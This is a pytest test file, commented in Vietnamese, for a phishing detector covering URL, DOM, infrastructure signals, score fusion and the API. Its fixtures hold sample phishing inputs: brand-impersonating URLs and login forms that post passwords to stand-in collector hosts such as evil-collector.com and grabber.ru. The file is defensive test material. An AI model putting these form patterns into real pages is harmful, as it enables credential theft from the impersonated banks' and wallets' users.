"""Test module models/detector.py — phát hiện phishing đa tầng.

Không cần network: mọi dữ liệu hạ tầng được truyền trực tiếp vào predict().
"""
import math
import pytest
from models.detector import (
    PhishingDetector,
    URLAnalyzer,
    DOMAnalyzer,
    InfraAnalyzer,
    VisualAnalyzer,
    ScoreFuser,
    SignalResult,
    _shannon_entropy,
    _extract_registered_domain,
    detect_brand,
    MODEL_VERSION,
    KB_VERSION,
)

# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------

@pytest.fixture
def det():
    return PhishingDetector()


def _make_signal(severity="medium", score=0.5, weight=1.0, code="TEST"):
    return SignalResult(code=code, message="test", severity=severity,
                        score=score, weight=weight)


# ---------------------------------------------------------------------------
# Test tiện ích nội bộ
# ---------------------------------------------------------------------------

class TestInternalUtils:
    def test_entropy_uniform(self):
        # "abcd" có 4 ký tự khác nhau → entropy = log2(4) = 2.0
        assert abs(_shannon_entropy("abcd") - 2.0) < 0.01

    def test_entropy_single_char(self):
        assert _shannon_entropy("aaaa") == 0.0

    def test_entropy_empty(self):
        assert _shannon_entropy("") == 0.0

    def test_extract_registered_domain_basic(self):
        # vietcombank.com.vn → registered domain = vietcombank.com.vn (3 nhãn vì com.vn là ccSLD)
        assert _extract_registered_domain("login.vietcombank.com.vn") == "vietcombank.com.vn"

    def test_extract_registered_domain_simple(self):
        assert _extract_registered_domain("example.com") == "example.com"

    def test_extract_registered_domain_ip(self):
        # IP trả về None vì chỉ có 4 nhãn số
        result = _extract_registered_domain("192.168.1.1")
        assert result is not None  # "1.1" — heuristic đơn giản

    def test_extract_registered_domain_single_label(self):
        assert _extract_registered_domain("localhost") is None


# ---------------------------------------------------------------------------
# Test URLAnalyzer
# ---------------------------------------------------------------------------

class TestURLAnalyzer:
    @pytest.fixture(autouse=True)
    def analyzer(self):
        self.a = URLAnalyzer()

    def test_clean_url_no_signals(self):
        signals = self.a.analyze("https://vietcombank.com.vn/login")
        codes = [s.code for s in signals]
        # URL sạch — không có tín hiệu nguy hiểm cao
        high_signals = [s for s in signals if s.severity == "high"]
        assert len(high_signals) == 0

    def test_ip_host_detected(self):
        signals = self.a.analyze("http://192.168.1.100/banking")
        codes = [s.code for s in signals]
        assert "URL_IP_HOST" in codes

    def test_suspicious_tld_xyz(self):
        signals = self.a.analyze("https://vietcombank-login.xyz/account")
        codes = [s.code for s in signals]
        assert "URL_SUSPICIOUS_TLD" in codes

    def test_excessive_subdomains(self):
        signals = self.a.analyze("https://a.b.c.vietcombank.com.vn/login")
        codes = [s.code for s in signals]
        assert "URL_EXCESSIVE_SUBDOMAINS" in codes

    def test_brand_in_subdomain(self):
        signals = self.a.analyze("https://vietcombank.evil-site.com/login")
        codes = [s.code for s in signals]
        assert "URL_BRAND_IN_SUBDOMAIN" in codes

    def test_http_not_https(self):
        signals = self.a.analyze("http://example.com/page")
        codes = [s.code for s in signals]
        assert "URL_NOT_HTTPS" in codes

    def test_sensitive_keywords(self):
        signals = self.a.analyze("https://mysite.com/login/verify/account")
        codes = [s.code for s in signals]
        assert "URL_SENSITIVE_KEYWORDS" in codes

    def test_high_entropy_domain(self):
        # Domain ngẫu nhiên: 20 ký tự khác nhau → entropy > 4.0
        signals = self.a.analyze("https://abcdefghij1234567890.top/get")
        codes = [s.code for s in signals]
        assert "URL_HIGH_ENTROPY" in codes

    def test_punycode_homoglyph(self):
        signals = self.a.analyze("https://xn--vietcmbank-y2a.com/login")
        codes = [s.code for s in signals]
        assert "URL_HOMOGLYPH" in codes

    def test_open_redirect_param(self):
        signals = self.a.analyze("https://site.com/page?redirect=http://evil.com")
        codes = [s.code for s in signals]
        assert "URL_OPEN_REDIRECT_PARAM" in codes


# ---------------------------------------------------------------------------
# Test DOMAnalyzer
# ---------------------------------------------------------------------------

class TestDOMAnalyzer:
    @pytest.fixture(autouse=True)
    def analyzer(self):
        self.a = DOMAnalyzer()

    def test_empty_dom(self):
        assert self.a.analyze(None) == []
        assert self.a.analyze("") == []

    def test_password_form(self):
        dom = "<html><body><form><input type='password'/></form></body></html>"
        codes = [s.code for s in self.a.analyze(dom)]
        assert "DOM_PASSWORD_FORM" in codes

    def test_external_form_action(self):
        dom = "<form action='https://evil-collector.com/grab'><input type='password'/></form>"
        codes = [s.code for s in self.a.analyze(dom)]
        assert "DOM_EXTERNAL_FORM_ACTION" in codes

    def test_hidden_iframe(self):
        dom = "<html><body><iframe style='display:none' src='x'></iframe></body></html>"
        codes = [s.code for s in self.a.analyze(dom)]
        assert "DOM_HIDDEN_IFRAME" in codes

    def test_meta_refresh(self):
        dom = "<meta http-equiv='refresh' content='0;url=https://phishing.com'/>"
        codes = [s.code for s in self.a.analyze(dom)]
        assert "DOM_META_REFRESH" in codes

    def test_urgency_language_vn(self):
        dom = "<p>Tài khoản bị khóa. Xác minh ngay để mở lại.</p>"
        codes = [s.code for s in self.a.analyze(dom)]
        assert "DOM_URGENCY_LANGUAGE" in codes

    def test_anti_debug(self):
        dom = "<script>document.oncontextmenu=function(){return false;}</script>"
        codes = [s.code for s in self.a.analyze(dom)]
        assert "DOM_ANTI_DEBUG" in codes

    def test_no_signals_clean_dom(self):
        dom = "<html><body><h1>Chào mừng!</h1><p>Trang tin tức bình thường.</p></body></html>"
        signals = self.a.analyze(dom)
        high = [s for s in signals if s.severity == "high"]
        assert len(high) == 0


# ---------------------------------------------------------------------------
# Test InfraAnalyzer
# ---------------------------------------------------------------------------

class TestInfraAnalyzer:
    @pytest.fixture(autouse=True)
    def analyzer(self):
        self.a = InfraAnalyzer()

    def test_none_infra(self):
        assert self.a.analyze(None) == []

    def test_unavailable_infra(self):
        assert self.a.analyze({"source": "unavailable"}) == []

    def test_very_new_domain(self):
        infra = {"source": "live", "whois": {"domain_age_days": 3}}
        codes = [s.code for s in self.a.analyze(infra)]
        assert "INFRA_VERY_NEW_DOMAIN" in codes

    def test_new_domain_30_days(self):
        infra = {"source": "live", "whois": {"domain_age_days": 20}}
        codes = [s.code for s in self.a.analyze(infra)]
        assert "INFRA_NEW_DOMAIN" in codes

    def test_young_domain_90_days(self):
        infra = {"source": "live", "whois": {"domain_age_days": 60}}
        codes = [s.code for s in self.a.analyze(infra)]
        assert "INFRA_YOUNG_DOMAIN" in codes

    def test_old_domain_no_signal(self):
        infra = {"source": "live", "whois": {"domain_age_days": 3650}}
        codes = [s.code for s in self.a.analyze(infra)]
        # Không có tín hiệu tuổi domain
        age_codes = [c for c in codes if "DOMAIN" in c]
        assert len(age_codes) == 0

    def test_low_ttl_fast_flux(self):
        infra = {"source": "live", "dns": {"ttl": 30, "a": ["1.2.3.4"]}}
        codes = [s.code for s in self.a.analyze(infra)]
        assert "INFRA_LOW_TTL" in codes

    def test_high_risk_country(self):
        infra = {"source": "live", "network": {"country": "KP", "asn": 12345}}
        codes = [s.code for s in self.a.analyze(infra)]
        assert "INFRA_HIGH_RISK_COUNTRY" in codes

    def test_new_tls_cert(self):
        infra = {"source": "live", "tls": {"cert_age_days": 1, "issuer": "Let's Encrypt"}}
        codes = [s.code for s in self.a.analyze(infra)]
        assert "INFRA_NEW_CERT" in codes


# ---------------------------------------------------------------------------
# Test ScoreFuser
# ---------------------------------------------------------------------------

class TestScoreFuser:
    @pytest.fixture(autouse=True)
    def fuser(self):
        self.f = ScoreFuser()

    def test_empty_signals(self):
        conf, is_phishing = self.f.fuse([])
        assert conf == 0.0
        assert is_phishing is False

    def test_all_low_score(self):
        signals = [_make_signal(score=0.1) for _ in range(5)]
        conf, is_phishing = self.f.fuse(signals)
        assert conf < 0.5
        assert is_phishing is False

    def test_high_score_triggers_phishing(self):
        signals = [_make_signal(severity="high", score=0.9, weight=2.0)]
        conf, is_phishing = self.f.fuse(signals)
        assert is_phishing is True
        assert conf >= 0.75  # floor từ strong signal

    def test_confidence_cap(self):
        # Nhiều tín hiệu mạnh không được vượt 0.98
        signals = [_make_signal(score=1.0, weight=10.0) for _ in range(10)]
        conf, _ = self.f.fuse(signals)
        assert conf <= 0.98

    def test_weighted_average(self):
        signals = [
            _make_signal(score=1.0, weight=1.0),
            _make_signal(score=0.0, weight=1.0),
        ]
        conf, _ = self.f.fuse(signals)
        assert abs(conf - 0.5) < 0.01


# ---------------------------------------------------------------------------
# Test detect_brand
# ---------------------------------------------------------------------------

class TestDetectBrand:
    def test_detect_vietcombank_in_url(self):
        assert detect_brand("https://vietcombank-login.com/", None) == "Vietcombank"

    def test_detect_momo_in_dom(self):
        dom = "<title>Đăng nhập MoMo</title>"
        assert detect_brand("https://totally-different.com/", dom) == "MoMo"

    def test_no_brand(self):
        assert detect_brand("https://random-site.com/page", "<html><p>Hello</p></html>") is None

    def test_detect_shopee(self):
        assert detect_brand("https://shopee-promo.xyz/login", None) == "Shopee"


# ---------------------------------------------------------------------------
# Test PhishingDetector end-to-end
# ---------------------------------------------------------------------------

class TestPhishingDetector:
    @pytest.fixture(autouse=True)
    def detector(self):
        self.d = PhishingDetector()

    def test_output_schema(self):
        """Kết quả phải có đúng các trường theo hợp đồng."""
        result = self.d.predict(
            url="https://example.com",
            dom=None,
            image_bytes=None,
            infrastructure=None,
        )
        assert "is_phishing" in result
        assert "confidence" in result
        assert "reasons" in result
        assert "model_version" in result
        assert "kb_version" in result
        assert isinstance(result["is_phishing"], bool)
        assert 0.0 <= result["confidence"] <= 1.0
        assert isinstance(result["reasons"], list)

    def test_model_version_fields(self):
        result = self.d.predict(url="https://example.com", dom=None,
                                image_bytes=None, infrastructure=None)
        assert result["model_version"] == MODEL_VERSION
        assert result["kb_version"] == KB_VERSION

    def test_clean_url_not_phishing(self):
        # URL sạch, domain lâu đời, không có brand keyword trong host
        result = self.d.predict(
            url="https://news-portal.com.vn/",
            dom="<html><body><h1>Tin tức hôm nay</h1></body></html>",
            image_bytes=None,
            infrastructure={"source": "live",
                            "whois": {"domain_age_days": 5000},
                            "dns": {"ttl": 3600}},
        )
        # URL sạch + domain lâu đời → không phải phishing
        assert result["is_phishing"] is False

    def test_phishing_url_detected(self):
        result = self.d.predict(
            url="https://vietcombank.evil-phishing-login.xyz/verify/account",
            dom=(
                "<html><body>"
                "<form action='https://data-collector.ru/grab'>"
                "<input type='password'/></form>"
                "<p>Tài khoản bị khóa. Xác minh ngay!</p>"
                "</body></html>"
            ),
            image_bytes=None,
            infrastructure={
                "source": "live",
                "whois": {"domain_age_days": 2},
                "dns": {"ttl": 30, "a": ["1.2.3.4"]},
                "network": {"country": "RU", "asn": 99999},
            },
        )
        assert result["is_phishing"] is True
        assert result["confidence"] > 0.5
        # Phải có ít nhất 1 reason
        assert len(result["reasons"]) > 0

    def test_reasons_have_required_fields(self):
        result = self.d.predict(
            url="https://vietcombank.evil-site.top/login",
            dom=None,
            image_bytes=None,
            infrastructure=None,
        )
        for reason in result["reasons"]:
            assert "code" in reason
            assert "message" in reason
            assert "severity" in reason
            assert reason["severity"] in ("low", "medium", "high")

    def test_brand_detected_when_phishing(self):
        result = self.d.predict(
            url="https://momo.evil-wallet.xyz/login/verify",
            dom="<title>Đăng nhập MoMo</title><form action='https://evil.com'><input type='password'/></form>",
            image_bytes=None,
            infrastructure={
                "source": "live",
                "whois": {"domain_age_days": 3},
                "dns": {"ttl": 60},
            },
        )
        if result["is_phishing"]:
            assert result.get("brand") is not None

    def test_no_network_calls(self, monkeypatch):
        """Đảm bảo detector không thực hiện network call."""
        import socket
        def fail(*a, **kw):
            raise AssertionError("Network access forbidden in detector!")
        monkeypatch.setattr(socket, "getaddrinfo", fail)
        monkeypatch.setattr(socket, "gethostbyname", fail)
        # Không được raise lỗi
        result = self.d.predict(
            url="http://192.168.1.1/banking",
            dom=None,
            image_bytes=None,
            infrastructure=None,
        )
        assert "is_phishing" in result

    def test_invalid_image_bytes_ignored(self):
        """Ảnh không hợp lệ không được crash detector."""
        result = self.d.predict(
            url="https://example.com",
            dom=None,
            image_bytes=b"not-a-real-image-bytes!!!",
            infrastructure=None,
        )
        assert "is_phishing" in result

    def test_very_long_dom_ok(self):
        """DOM lớn (đã pass validation) phải xử lý được."""
        big_dom = "<html><body>" + ("<p>Normal content</p>" * 10000) + "</body></html>"
        result = self.d.predict(
            url="https://example.com",
            dom=big_dom,
            image_bytes=None,
            infrastructure=None,
        )
        assert "is_phishing" in result


# ---------------------------------------------------------------------------
# Test tích hợp với API (is_mock phải là False sau tích hợp)
# ---------------------------------------------------------------------------

class TestAPIIntegration:
    """Kiểm tra API endpoint sau khi tích hợp detector thật."""

    TOKEN = "T" * 40

    @pytest.fixture
    def client(self, monkeypatch):
        from fastapi.testclient import TestClient
        from api import main
        monkeypatch.setenv("PHISHVN_API_TOKEN", self.TOKEN)
        main._RATE_EVENTS.clear()
        return TestClient(main.app)

    def payload(self, **kwargs):
        return {"token": self.TOKEN, "url": "https://example.com", **kwargs}

    def test_real_detector_returns_not_mock(self, client):
        """Sau tích hợp, is_mock phải là False."""
        r = client.post("/v1/analyze", json=self.payload())
        assert r.status_code == 200
        data = r.json()
        assert data["is_mock"] is False

    def test_real_response_has_model_version(self, client):
        from api import main
        r = client.post("/v1/analyze", json=self.payload())
        assert r.status_code == 200
        data = r.json()
        assert data["version"]["model"] in (MODEL_VERSION, main.MODEL_VERSION)
        assert data["version"]["kb"] in (KB_VERSION, main.KB_VERSION)

    def test_phishing_url_via_api(self, client):
        phish_payload = self.payload(
            url="https://vietcombank.phishing-evil.xyz/login/verify/account",
            dom=(
                "<form action='https://grabber.ru/collect'>"
                "<input type='password'/></form>"
                "<p>Tài khoản bị khóa. Xác minh ngay!</p>"
            ),
        )
        r = client.post("/v1/analyze", json=phish_payload)
        assert r.status_code == 200
        data = r.json()
        # Phải phát hiện được hoặc có reasons
        assert len(data["reasons"]) > 0

    def test_reasons_match_contract(self, client):
        """Mỗi reason phải có code đúng pattern [A-Z][A-Z0-9_]{2,40}."""
        import re
        r = client.post("/v1/analyze", json=self.payload(
            url="https://momo.fake-wallet.xyz/dang-nhap"
        ))
        assert r.status_code == 200
        pattern = re.compile(r"^[A-Z][A-Z0-9_]{2,40}$")
        for reason in r.json()["reasons"]:
            assert pattern.match(reason["code"]), f"Code không hợp lệ: {reason['code']}"
